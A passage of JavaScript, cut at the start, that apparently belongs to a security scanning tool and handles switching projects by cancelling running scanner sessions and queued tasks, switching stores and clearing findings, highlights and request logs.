    projectGeneration += 1;
    queueStore.clearTasks();
    await queueStore.cancelActiveRunnables("ProjectChanged");
    const runningSessionIds = scannerStore.listRunningSessionIds();
    for (const sessionId of runningSessionIds) {
      const runnable = scannerStore.getRunnable(sessionId);
      scannerStore.interruptSession(sessionId, "ProjectChanged", "");
      void runnable?.cancel("ProjectChanged");
    }
    await configStore.switchProject(projectId);
    await scannerStore.switchProject(projectId);
    queueStore.switchProject(projectId);
    FindingsStore.get().clear();
    HistoryHighlightStore.get().switchProject();
    RequestLogStore.get().clear();
  });
}
export {
  init
};
